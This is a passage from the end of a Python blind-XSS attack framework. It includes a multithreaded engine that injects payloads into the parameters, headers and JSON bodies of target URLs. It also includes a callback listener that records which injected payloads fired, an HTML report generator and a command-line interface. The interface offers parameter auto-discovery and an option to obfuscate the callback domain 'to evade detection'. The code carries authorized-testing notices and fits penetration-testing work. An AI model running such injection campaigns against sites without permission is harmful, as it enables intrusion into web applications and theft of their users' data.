                    logger.info(f"📈 Progress: {completed}/{total_tests} ({progress:.1f}%)")
        
        # Execute with threading
        for target in targets:
            for point in injection_points:
                for payload_id, payload in payloads:
                    for method in methods:
                        
                        # Create and start thread
                        thread = threading.Thread(
                            target=worker,
                            args=(target, point, payload_id, payload, method)
                        )
                        thread.start()
                        self.active_threads.append(thread)
                        
                        # Wait if max threads reached
                        if len(self.active_threads) >= self.max_threads:
                            for t in self.active_threads:
                                t.join()
                            self.active_threads = []
                            time.sleep(self.delay)
        
        # Wait for remaining threads
        for thread in self.active_threads:
            thread.join()
        
        logger.info(f"\n✅ Injection complete! Total tests: {completed}")
    
    def save_results(self, filepath: str = None) -> bool:
        """Save injection results to JSON"""
        if filepath is None:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            filepath = RESULTS_DIR / f"results_{timestamp}.json"
        
        # Group by status code
        by_status = defaultdict(int)
        by_error = defaultdict(int)
        
        for result in self.results:
            if result.status_code:
                by_status[result.status_code] += 1
            if result.error:
                by_error[result.error] += 1
        
        data = {
            "total_tests": len(self.results),
            "summary": {
                "status_codes": dict(by_status),
                "errors": dict(by_error)
            },
            "results": [result.to_dict() for result in self.results]
        }
        
        return save_json(data, filepath)


# ═══════════════════════════════════════════════════════════════════════════
# Report Generator
# ═══════════════════════════════════════════════════════════════════════════

class ReportGenerator:
    """Generate comprehensive test reports"""
    
    @staticmethod
    def generate_html_report(
        targets: List[str],
        injection_results: List[InjectionResult],
        callback_hits: List[CallbackHit],
        output_file: str = None
    ) -> str:
        """Generate an HTML report"""
        
        if output_file is None:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            output_file = RESULTS_DIR / f"report_{timestamp}.html"
        
        # Calculate statistics
        total_tests = len(injection_results)
        total_hits = len(callback_hits)
        success_rate = (total_hits / total_tests * 100) if total_tests > 0 else 0
        
        # Group hits by payload ID
        hits_by_payload = defaultdict(list)
        for hit in callback_hits:
            hits_by_payload[hit.payload_id].append(hit)
        
        html = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Blind XSS Test Report</title>
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}
        body {{ font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background: #f5f5f5; padding: 20px; }}
        .container {{ max-width: 1200px; margin: 0 auto; background: white; padding: 30px; border-radius: 10px; box-shadow: 0 2px 10px rgba(0,0,0,0.1); }}
        h1 {{ color: #2c3e50; margin-bottom: 30px; border-bottom: 3px solid #3498db; padding-bottom: 15px; }}
        h2 {{ color: #34495e; margin-top: 30px; margin-bottom: 15px; }}
        .stats {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 20px; margin-bottom: 30px; }}
        .stat-card {{ background: linear-gradient(135deg, #667eea 0%, #764ba2 100%); color: white; padding: 20px; border-radius: 8px; text-align: center; }}
        .stat-value {{ font-size: 2.5em; font-weight: bold; margin-bottom: 5px; }}
        .stat-label {{ font-size: 0.9em; opacity: 0.9; }}
        table {{ width: 100%; border-collapse: collapse; margin-top: 20px; }}
        th, td {{ padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }}
        th {{ background: #3498db; color: white; font-weight: 600; }}
        tr:hover {{ background: #f8f9fa; }}
        .success {{ color: #27ae60; font-weight: bold; }}
        .error {{ color: #e74c3c; }}
        .code {{ background: #ecf0f1; padding: 2px 6px; border-radius: 3px; font-family: 'Courier New', monospace; font-size: 0.9em; }}
        .hit-details {{ background: #e8f4f8; padding: 15px; border-left: 4px solid #3498db; margin: 10px 0; border-radius: 4px; }}
        .timestamp {{ color: #7f8c8d; font-size: 0.9em; }}
    </style>
</head>
<body>
    <div class="container">
        <h1>🎯 Blind XSS Testing Report</h1>
        
        <div class="stats">
            <div class="stat-card">
                <div class="stat-value">{total_tests}</div>
                <div class="stat-label">Total Tests</div>
            </div>
            <div class="stat-card" style="background: linear-gradient(135deg, #f093fb 0%, #f5576c 100%);">
                <div class="stat-value">{total_hits}</div>
                <div class="stat-label">Callback Hits</div>
            </div>
            <div class="stat-card" style="background: linear-gradient(135deg, #4facfe 0%, #00f2fe 100%);">
                <div class="stat-value">{success_rate:.1f}%</div>
                <div class="stat-label">Success Rate</div>
            </div>
            <div class="stat-card" style="background: linear-gradient(135deg, #43e97b 0%, #38f9d7 100%);">
                <div class="stat-value">{len(targets)}</div>
                <div class="stat-label">Targets Tested</div>
            </div>
        </div>
        
        <h2>📍 Callback Hits</h2>
        {ReportGenerator._generate_hits_table(callback_hits)}
        
        <h2>📊 Injection Results Summary</h2>
        {ReportGenerator._generate_summary_table(injection_results)}
        
        <div class="timestamp" style="margin-top: 30px; text-align: center;">
            Generated: {datetime.now().strftime("%Y-%m-%d %H:%M:%S")}
        </div>
    </div>
</body>
</html>"""
        
        # Save report
        with open(output_file, 'w', encoding='utf-8') as f:
            f.write(html)
        
        logger.info(f"📄 HTML report saved: {output_file}")
        return str(output_file)
    
    @staticmethod
    def _generate_hits_table(hits: List[CallbackHit]) -> str:
        """Generate HTML table for callback hits"""
        
        if not hits:
            return "<p>No callback hits recorded.</p>"
        
        rows = []
        for hit in hits:
            rows.append(f"""
            <tr>
                <td class="code">{hit.payload_id}</td>
                <td>{hit.source_ip}</td>
                <td>{hit.user_agent[:60]}...</td>
                <td class="code">{hit.path[:50]}...</td>
                <td class="timestamp">{hit.timestamp}</td>
            </tr>
            """)
        
        return f"""
        <table>
            <thead>
                <tr>
                    <th>Payload ID</th>
                    <th>Source IP</th>
                    <th>User Agent</th>
                    <th>Path</th>
                    <th>Timestamp</th>
                </tr>
            </thead>
            <tbody>
                {''.join(rows)}
            </tbody>
        </table>
        """
    
    @staticmethod
    def _generate_summary_table(results: List[InjectionResult]) -> str:
        """Generate HTML table for injection summary"""
        
        # Group by status code
        status_counts = defaultdict(int)
        for result in results:
            if result.status_code:
                status_counts[result.status_code] += 1
            else:
                status_counts["Error"] += 1
        
        rows = []
        for status, count in sorted(status_counts.items()):
            percentage = (count / len(results) * 100) if results else 0
            rows.append(f"""
            <tr>
                <td class="code">{status}</td>
                <td>{count}</td>
                <td>{percentage:.1f}%</td>
            </tr>
            """)
        
        return f"""
        <table>
            <thead>
                <tr>
                    <th>Status/Error</th>
                    <th>Count</th>
                    <th>Percentage</th>
                </tr>
            </thead>
            <tbody>
                {''.join(rows)}
            </tbody>
        </table>
        """


# ═══════════════════════════════════════════════════════════════════════════
# Main Application
# ═══════════════════════════════════════════════════════════════════════════

class BXSSApplication:
    """Main application controller"""
    
    def __init__(self, args):
        self.args = args
        self.callback_server: Optional[CallbackServer] = None
        self.targets: List[str] = []
        self.injection_points: List[str] = []
        self.session: Optional[requests.Session] = None
        
        # Setup signal handler for graceful shutdown
        signal.signal(signal.SIGINT, self._signal_handler)
    
    def _signal_handler(self, sig, frame):
        """Handle Ctrl+C gracefully"""
        logger.info("\n\n🛑 Shutting down gracefully...")
        
        if self.callback_server:
            self.callback_server.stop()
        
        sys.exit(0)
    
    def run(self):
        """Main execution flow"""
        
        # Print banner
        self._print_banner()
        
        # Setup logging
        log_file = LOG_DIR / f"bxss_{datetime.now().strftime('%Y%m%d_%H%M%S')}.log"
        global logger
        logger = setup_logging(self.args.verbose, log_file)
        
        # Validate configuration
        if not self._validate_config():
            return
        
        # Setup callback server
        callback_domain = self._setup_callback()
        
        # Load targets
        self._load_targets()
        
        # Discover or load injection points
        self._load_injection_points()
        
        # Create session
        self.session = create_session(self.args.proxy, self.args.timeout)
        
        # Generate payloads
        payload_gen = PayloadGenerator(callback_domain)
        
        # Create injection engine
        engine = InjectionEngine(
            self.session,
            payload_gen,
            self.args.threads,
            self.args.delay,
            self.args.encode
        )
        
        # Parse methods
        methods = [HTTPMethod[m.upper()] for m in self.args.methods.split(',')]
        
        # Determine injection point type
        point_type = InjectionPoint.JSON_BODY if self.args.json else InjectionPoint.PARAMETER
        
        # Run injection campaign
        engine.inject_batch(
            self.targets,
            self.injection_points,
            methods,
            point_type
        )
        
        # Save results
        engine.save_results()
        
        # Wait for callbacks if server is running
        if self.callback_server and self.args.listen:
            logger.info("\n{'═'*60}")
            logger.info("⏳ Waiting for callbacks... (Ctrl+C to stop)")
            logger.info("{'═'*60}\n")
            
            try:
                while True:
                    time.sleep(1)
            except KeyboardInterrupt:
                pass
        
        # Generate report
        if self.callback_server:
            self.callback_server.save_hits()
            
            ReportGenerator.generate_html_report(
                self.targets,
                engine.results,
                self.callback_server.get_hits()
            )
        
        logger.info("\n✅ All done! Check the results directory for outputs.")
    
    def _print_banner(self):
        """Print application banner"""
        banner = f"""
╔══════════════════════════════════════════════════════════════════╗
║                                                                  ║
║     ██████╗ ██╗  ██╗███████╗███████╗                            ║
║     ██╔══██╗╚██╗██╔╝██╔════╝██╔════╝                            ║
║     ██████╔╝ ╚███╔╝ ███████╗███████╗                            ║
║     ██╔══██╗ ██╔██╗ ╚════██║╚════██║                            ║
║     ██████╔╝██╔╝ ██╗███████║███████║                            ║
║     ╚═════╝ ╚═╝  ╚═╝╚══════╝╚══════╝                            ║
║                                                                  ║
║          Advanced Blind XSS Testing Framework v{VERSION:6}          ║
║                                                                  ║
║     ⚠️  FOR AUTHORIZED SECURITY TESTING ONLY ⚠️                  ║
║                                                                  ║
╚══════════════════════════════════════════════════════════════════╝
"""
        print(banner)
    
    def _validate_config(self) -> bool:
        """Validate configuration"""
        
        if not self.args.callback_domain and not self.args.listen:
            logger.error("❌ Must provide --callback-domain or --listen")
            return False
        
        if not self.args.target and not os.path.exists(self.args.urls_file):
            logger.error("❌ No targets provided")
            return False
        
        return True
    
    def _setup_callback(self) -> str:
        """Setup callback server or use provided domain"""
        
        if self.args.listen:
            self.callback_server = CallbackServer(self.args.port)
            
            if not self.callback_server.start():
                logger.error("❌ Failed to start callback server")
                sys.exit(1)
            
            # Use provided domain or localhost
            callback_domain = self.args.callback_domain or f"localhost:{self.args.port}"
        else:
            callback_domain = self.args.callback_domain
        
        logger.info(f"🎯 Callback domain: {callback_domain}")
        return callback_domain
    
    def _load_targets(self):
        """Load target URLs"""
        
        if self.args.target:
            self.targets = [self.args.target]
        else:
            self.targets = load_file_lines(self.args.urls_file)
        
        # Validate URLs
        self.targets = [url for url in self.targets if validate_url(url)]
        
        if not self.targets:
            logger.error("❌ No valid targets found")
            sys.exit(1)
        
        logger.info(f"🎯 Loaded {len(self.targets)} target(s)")
    
    def _load_injection_points(self):
        """Load or discover injection points"""
        
        if self.args.fuzz_params is not None:
            # Run automated discovery
            wordlist = self.args.fuzz_params if isinstance(self.args.fuzz_params, str) else None
            
            discoverer = ParameterDiscovery(wordlist)
            methods = [m.strip() for m in self.args.methods.split(',')]
            
            results = discoverer.discover_all(self.targets, methods)
            
            # Aggregate all discovered params
            all_params = set()
            for params in results.values():
                all_params.update(params)
            
            self.injection_points = list(all_params)
        
        elif self.args.params:
            # Use provided params
            self.injection_points = [p.strip() for p in self.args.params.split(',')]
        
        elif self.args.headers or self.args.headers_file:
            # Use headers
            self.injection_points = []
            
            if self.args.headers:
                self.injection_points.extend([h.strip() for h in self.args.headers.split(',')])
            
            if self.args.headers_file:
                self.injection_points.extend(load_file_lines(self.args.headers_file))
        
        else:
            # Default headers
            self.injection_points = load_file_lines(DEFAULT_HEADERS_FILE)
        
        if not self.injection_points:
            logger.error("❌ No injection points found")
            sys.exit(1)
        
        logger.info(f"📍 Loaded {len(self.injection_points)} injection point(s)")


# ═══════════════════════════════════════════════════════════════════════════
# CLI Argument Parser
# ═══════════════════════════════════════════════════════════════════════════

def create_parser() -> argparse.ArgumentParser:
    """Create and configure argument parser"""
    
    parser = argparse.ArgumentParser(
        description=f"Advanced Blind XSS Testing Framework v{VERSION}",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  # Basic usage with callback domain
  python bxss_advanced.py --target https://example.com/feedback --callback-domain your.xss.ht --params "name,email,message"
  
  # Auto-discover parameters
  python bxss_advanced.py --target https://example.com/form --fuzz-params --callback-domain your.xss.ht
  
  # Test multiple targets with local callback
  python bxss_advanced.py --urls-file targets.txt --listen --port 9000 --params "q,search,query"
  
  # JSON mode with proxy
  python bxss_advanced.py --target https://api.example.com --json --params "input" --proxy http://127.0.0.1:8080 --callback-domain your.xss.ht
  
  # Advanced: Multiple methods, custom payloads, obfuscation
  python bxss_advanced.py --target https://example.com --payloads-file custom.txt --methods "POST,PUT" --obfuscate-domain --listen

⚠️  LEGAL NOTICE: Only use on authorized targets. Unauthorized testing is illegal.
        """
    )
    
    # Target configuration
    target_group = parser.add_argument_group('Target Configuration')
    target_group.add_argument('--target', help='Single target URL')
    target_group.add_argument('--urls-file', default=DEFAULT_URLS_FILE, 
                             help=f'File with target URLs (default: {DEFAULT_URLS_FILE})')
    
    # Injection points
    points_group = parser.add_argument_group('Injection Points')
    points_group.add_argument('--params', help='Comma-separated parameter names (e.g., name,email,message)')
    points_group.add_argument('--fuzz-params', nargs='?', const=True,
                             help='Auto-discover parameters (optionally specify wordlist file)')
    points_group.add_argument('--headers', help='Comma-separated header names (e.g., User-Agent,Referer)')
    points_group.add_argument('--headers-file', help='File with header names (one per line)')
    
    # Payloads
    payload_group = parser.add_argument_group('Payload Configuration')
    payload_group.add_argument('--payloads-file', help='Custom payload file (one per line)')
    payload_group.add_argument('--payloads-dir', help='Directory with payload files (.txt)')
    payload_group.add_argument('--obfuscate-domain', action='store_true',
                              help='Obfuscate callback domain to evade detection')
    
    # HTTP configuration
    http_group = parser.add_argument_group('HTTP Configuration')
    http_group.add_argument('--methods', default='POST',
                           help='Comma-separated HTTP methods (default: POST)')
    http_group.add_argument('--json', action='store_true',
                           help='Send payloads as JSON body (for APIs)')
    http_group.add_argument('--encode', action='store_true',
                           help='URL-encode payloads')
    http_group.add_argument('--timeout', type=int, default=10,
                           help='Request timeout in seconds (default: 10)')
    
    # Callback
    callback_group = parser.add_argument_group('Callback Configuration')
    callback_group.add_argument('--callback-domain', '-c',
                               help='Callback domain (e.g., your.xss.ht)')
    callback_group.add_argument('--listen', action='store_true',
                               help='Start local callback server')
    callback_group.add_argument('--port', type=int, default=9000,
                               help='Local callback server port (default: 9000)')
    
    # Performance
    perf_group = parser.add_argument_group('Performance & Threading')
    perf_group.add_argument('--threads', type=int, default=5,
                           help='Number of concurrent threads (default: 5)')
    perf_group.add_argument('--delay', type=float, default=0.3,
                           help='Delay between request batches in seconds (default: 0.3)')
    
    # Network
    network_group = parser.add_argument_group('Network Configuration')
    network_group.add_argument('--proxy', help='HTTP/HTTPS proxy (e.g., http://127.0.0.1:8080)')
    
    # Logging
    log_group = parser.add_argument_group('Logging & Output')
    log_group.add_argument('--verbose', '-v', action='store_true',
                          help='Enable verbose logging')
    
    return parser


# ═══════════════════════════════════════════════════════════════════════════
# Entry Point
# ═══════════════════════════════════════════════════════════════════════════

def main():
    """Main entry point"""
    
    parser = create_parser()
    args = parser.parse_args()
    
    # Create and run application
    app = BXSSApplication(args)
    app.run()


if __name__ == "__main__":
    main()
